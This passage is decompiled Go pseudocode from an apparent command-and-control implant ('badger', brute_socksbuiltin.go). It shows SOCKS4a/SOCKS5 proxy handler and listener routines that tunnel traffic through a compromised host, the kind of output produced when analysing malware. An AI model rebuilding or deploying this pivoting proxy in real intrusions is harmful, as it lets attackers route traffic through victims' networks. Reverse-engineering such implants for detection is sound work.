  _BYTE *v16; // [rsp+2h] [rbp-48h]
  __int64 v17; // [rsp+Ah] [rbp-40h]
  _QWORD v18[2]; // [rsp+12h] [rbp-38h] BYREF
  _QWORD v19[3]; // [rsp+22h] [rbp-28h] BYREF
  __int64 (**v20)(void); // [rsp+3Ah] [rbp-10h] BYREF
  void *v21; // [rsp+62h] [rbp+18h]
  void *v22; // [rsp+62h] [rbp+18h]
  __int64 v23; // [rsp+6Ah] [rbp+20h]
  __int64 v24; // [rsp+6Ah] [rbp+20h]
  __int64 v25; // [rsp+72h] [rbp+28h]
  void *v26; // [rsp+7Ah] [rbp+30h]
  void *v27; // [rsp+7Ah] [rbp+30h]
  _WORD *v28; // [rsp+82h] [rbp+38h]
  _WORD *v29; // [rsp+82h] [rbp+38h]
  __int64 v30; // [rsp+8Ah] [rbp+40h]
  __int64 v31; // [rsp+8Ah] [rbp+40h]
  __int64 v32; // [rsp+92h] [rbp+48h]
  __int64 v33; // [rsp+92h] [rbp+48h]
  __int64 v34; // [rsp+9Ah] [rbp+50h]
  __int64 v35; // [rsp+9Ah] [rbp+50h]
  _2__QWORDs v36; // 0:kr00_16.16
  _2__QWORDs v37; // 0:kr10_16.16
  _2__QWORDs v38; // 0:kr20_16.16

  while ( (unsigned __int64)&v20 <= *(_QWORD *)(v11 + 16) )
  {
    v22 = a1;
    v24 = a2;
    v25 = a3;
    v27 = a4;
    v29 = a5;
    v31 = a6;
    v33 = a7;
    v35 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v22;
    a2 = v24;
    a3 = v25;
    a4 = v27;
    a5 = v29;
    a6 = v31;
    a7 = v33;
    a8 = v35;
  }
  v17 = a3;
  v26 = a4;
  v34 = a8;
  v23 = a2;
  v30 = a6;
  v28 = a5;
  v32 = a7;
  v21 = a1;
  v19[0] = main.socksProxyHandler.func1;
  v19[1] = a3;
  v19[2] = a4;
  v20 = (__int64 (**)(void))v19;
  v16 = (_BYTE *)runtime.makeslice(&RTYPE_uint8, 1024, 1024);
  v12 = (*(__int64 (__golang **)(void *, _BYTE *, __int64, __int64))(v17 + 40))(v26, v16, 1024, 1024);
  if ( v12 <= 0 )
    return (*v20)();
  if ( v30 == 2 )
  {
    v14 = v28;
    if ( *v28 == 24884 )
    {
      if ( *v16 == 4 )
      {
        if ( v16[1] == 1 )
        {
          if ( v16[4] != 0 || v16[5] != 0 || v16[6] != 0 )
          {
            if ( (unsigned __int64)v12 > 0x400 )
              runtime.panicSliceAcap(v12, v13);
            main.tunnelSocks4a((__int64)v21, v23, (__int64)v16, v12, 1024, v17, v26, 0, 2);
          }
          else
          {
            if ( (unsigned __int64)v12 > 0x400 )
              runtime.panicSliceAcap(v12, v13);
            main.tunnelSocks4a((__int64)v21, v23, (__int64)v16, v12, 1024, v17, v26, 1, 2);
          }
        }
        else
        {
          v37 = ((_2__QWORDs (__golang *)(void *))*(_QWORD *)(v17 + 48))(v26);
          v38 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v37._0 + 32LL))(v37._1);
          v18[0] = &RTYPE_string;
          v18[1] = runtime.convTstring(v38._0, v38._1);
          v36 = fmt.Sprintf("Socks4 client (%v) requested 'bind' method. Not Supported", 57, v18, 1, 1);
          main.socks_telemetry_logger(v36._0, v36._1);
        }
      }
      else
      {
        main.socks_telemetry_logger((__int64)"Non Socks4a TCP connection established", 38);
      }
      return (*v20)();
    }
  }
  else
  {
    v14 = v28;
  }
  if ( v30 == 1 && *v14 == 53 )
  {
    if ( *v16 == 5 )
    {
      if ( (unsigned __int8)main.socks5Handshake(v17, (__int64)v26, v32, v34, a10, a11) != 0 )
        main.socks5Handler(v21, v23, v17, v26);
      else
        main.socks_telemetry_logger((__int64)"Socks5 client authentication failed", 35);
    }
    else
    {
      main.socks_telemetry_logger((__int64)"Non Socks5 TCP connection established", 37);
    }
  }
  return (*v20)();
}


/* ---- main.socksProxyHandler.func1  @ ./brute_socksbuiltin.go:293  ---- */


/* ---- main.startSocksProxyListener  @ ./brute_socksbuiltin.go:325  ---- */
// main.startSocksProxyListener
__int64 __golang main.startSocksProxyListener(
        void *a1,
        __int64 a2,
        void *a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        void *a7,
        __int64 a8,
        __int64 a9,
        void *a10,
        __int64 a11)
{
  __int64 v11; // rdx
  __int64 v12; // r14
  __int64 v13; // rbx
  __int64 v14; // rax
  __int64 v15; // rax
  _QWORD *v16; // rax
  __int64 v17; // rdx
  void **v18; // r11
  void *v19; // rax
  _QWORD *v20; // rax
  void *v21; // rdx
  void **v22; // r11
  _QWORD *v23; // rax
  __int64 v24; // r10
  void **v25; // r11
  __int64 v26; // rbx
  __int64 v27; // rax
  __int64 v28; // rax
  void *v30; // rsi
  void **v31; // r11
  _QWORD *v32; // rax
  __int64 v33; // rbx
  char v34[24]; // [rsp+68h] [rbp-90h] BYREF
  char v35; // [rsp+80h] [rbp-78h] BYREF
  char v36[32]; // [rsp+88h] [rbp-70h] BYREF
  void *v37; // [rsp+A8h] [rbp-50h]
  void *v38; // [rsp+B0h] [rbp-48h]
  void *v39; // [rsp+B8h] [rbp-40h]
  __int64 v40; // [rsp+C0h] [rbp-38h]
  __int64 v41; // [rsp+C8h] [rbp-30h]
  __int128 v42; // [rsp+D0h] [rbp-28h] BYREF
  __int128 v43; // [rsp+E0h] [rbp-18h]
  void *v44; // [rsp+110h] [rbp+18h]
  void *v45; // [rsp+110h] [rbp+18h]
  __int64 v46; // [rsp+118h] [rbp+20h]
  __int64 v47; // [rsp+118h] [rbp+20h]
  void *v48; // [rsp+120h] [rbp+28h]
  void *v49; // [rsp+120h] [rbp+28h]
  __int64 v50; // [rsp+128h] [rbp+30h]
  __int64 v51; // [rsp+128h] [rbp+30h]
  __int64 v52; // [rsp+130h] [rbp+38h]
  __int64 v53; // [rsp+130h] [rbp+38h]
  __int64 v54; // [rsp+138h] [rbp+40h]
  __int64 v55; // [rsp+138h] [rbp+40h]
  void *v56; // [rsp+140h] [rbp+48h]
  void *v57; // [rsp+140h] [rbp+48h]
  __int64 v58; // [rsp+148h] [rbp+50h]
  __int64 v59; // [rsp+148h] [rbp+50h]
  $7A5FA98302BFA6D5BDFD13F0653B62E6 *v60; // 0:rax.8
  _2__QWORDs v61; // 0:kr00_16.16
  _2__QWORDs v62; // 0:kr10_16.16
  _2__QWORDs v63; // 0:kr20_16.16
  _2__QWORDs v64; // 0:kr30_16.16
  _2__QWORDs v65; // 0:kr40_16.16
  _2__QWORDs v66; // 0:kr50_16.16
  _2__QWORDs v67; // 0:kr70_16.16
  _3__QWORDs v68; // 0:krA0_24.24
  _4__QWORDs v69; // 0:kr80_32.32

  while ( (unsigned __int64)&v35 <= *(_QWORD *)(v12 + 16) )
  {
    v45 = a1;
    v47 = a2;
    v49 = a3;
    v51 = a4;
    v53 = a5;
    v55 = a6;
    v57 = a7;
    v59 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v45;
    a2 = v47;
    a3 = v49;
    a4 = v51;
    a5 = v53;
    a6 = v55;
    a7 = v57;
    a8 = v59;
  }
  v46 = a2;
  v44 = a1;
  v56 = a7;
  v58 = a8;
  v50 = a4;
  v54 = a6;
  v52 = a5;
  v48 = a3;
  if ( strings.Index(1, a5, v11, &unk_90EFD8) < 0 )
  {
    v61 = runtime.concatstring2(0, &unk_90EFD8, 1, v52, v54);
    v14 = v61._0;
    v13 = v61._1;
  }
  else
  {
    v13 = v54;
    v14 = v52;
  }
  v69 = net.Listen(unk_84C189, 3, v14, v13);
  if ( v69._2 != 0 )
  {
    v67 = ((_2__QWORDs (__golang *)(_QWORD, _QWORD))*(_QWORD *)(v69._2 + 24LL))(v69._3, v69._1);
    v39 = (void *)v67._0;
    v42 = 0;
    v43 = 0;
    v27 = runtime.convTstring(v52, v54);
    *(_QWORD *)&v42 = &RTYPE_string;
    *((_QWORD *)&v42 + 1) = v27;
    v28 = runtime.convTstring(v39, v67._1);
    *(_QWORD *)&v43 = &RTYPE_string;
    *((_QWORD *)&v43 + 1) = v28;
    v64 = fmt.Sprintf("Error starting socks proxy on '%s' => %s", 40, &v42, 2, 2);
    return main.verbosity_logger(v64._0, v64._1);
  }
  else
  {
    v37 = (void *)v69._1;
    main.addToBadgerMeta((__int64)v44, v46, (__int64)"socks", 5, v52, v54);
    v15 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1);
    if ( (_DWORD)v15 != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898F0);
    v41 = runtime.makemap_small(v15);
    v40 = runtime.convTstring(v52, v54);
    v16 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v41, "socks_port", 10);
    *v16 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v18 = runtime.gcWriteBarrier2();
      v17 = v40;
      *v18 = (void *)v40;
      v18[1] = (void *)v16[1];
    }
    else
    {
      v17 = v40;
    }
    v16[1] = v17;
    if ( v69._0 != 0 )
      v19 = *(void **)(v69._0 + 8LL);
    else
      v19 = nullptr;
    v39 = v19;
    v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v41, "proxy_socket", 12);
    *v20 = v39;
    if ( dword_B89DB0 != 0 )
    {
      v22 = runtime.gcWriteBarrier2();
      v21 = v37;
      *v22 = v37;
      v22[1] = (void *)v20[1];
    }
    else
    {
      v21 = v37;
    }
    v20[1] = v21;
    v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59110, v44, v46);
    *v23 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v25 = runtime.gcWriteBarrier2();
      v24 = v41;
      *v25 = (void *)v41;
      v25[1] = (void *)v23[1];
    }
    else
    {
      v24 = v41;
    }
    v23[1] = v24;
    v26 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
    if ( (_DWORD)v26 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898F0, v26);
    v62 = runtime.concatstring3(v36, "Socks", 5, v48, v50, " started", 8);
    main.badger_logger((uint8 *)v62._0, v62._1, (__int64)v44, v46, 1);
    v63 = runtime.concatstring5(
            0,
            (unsigned int)"Started Socks",
            13,
            (_DWORD)v48,
            v50,
            (unsigned int)" proxy:",
            7,
            v52,
            v54,
            (__int64)" (Make sure this port is whitelisted, else everyone on internet can access it)",
            78);
    main.verbosity_logger(v63._0, v63._1);
    while ( 1 )
    {
      v68 = ((_3__QWORDs (__golang *)(void *))*(_QWORD *)(v69._0 + 24LL))(v37);
      if ( v68._2 != 0 )
        break;
      v38 = (void *)v68._1;
      v39 = (void *)v68._0;
      v60 = ($7A5FA98302BFA6D5BDFD13F0653B62E6 *)runtime.newobject(&RTYPE_$7A5FA98302BFA6D5BDFD13F0653B62E6);
      v60->.F = (uintptr)main.startSocksProxyListener.func1;
      v60->.autotmp_26.len = v46;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = v44;
      v60->.autotmp_26.str = (uint8 *)v44;
      v60->.autotmp_27.tab = v39;
      if ( dword_B89DB0 != 0 )
      {
        v31 = runtime.gcWriteBarrier1();
        v30 = v38;
        *v31 = v38;
      }
      else
      {
        v30 = v38;
      }
      v60->.autotmp_27.data = v30;
      v60->.autotmp_28.len = v50;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = v48;
      v60->.autotmp_28.str = (uint8 *)v48;
      v60->.autotmp_29.len = v58;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = v56;
      v60->.autotmp_29.str = (uint8 *)v56;
      v60->.autotmp_30.len = a11;
      if ( dword_B89DB0 != 0 )
        *runtime.gcWriteBarrier1() = a10;
      v60->.autotmp_30.str = (uint8 *)a10;
      runtime.newproc(v60);
    }
    v65 = runtime.concatstring4(v34, "Stopped Socks", 13, v48, v50, " proxy:", 7, v52, v54);
    v66 = fmt.Sprintf(v65._0, v65._1, 0, 0, 0);
    main.verbosity_logger(v66._0, v66._1);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590C8, v44, v46)._1 != 0 )
    {
      v32 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590C8, v44, v46);
      if ( (RTYPE *)*v32 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*v32, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v32[1], "socks", 5);
    }
    v33 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v33 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v33);
    return runtime.newproc(off_8956B8);
  }
}


/* ---- main.startSocksProxyListener.func1  @ ./brute_socksbuiltin.go:352  ---- */

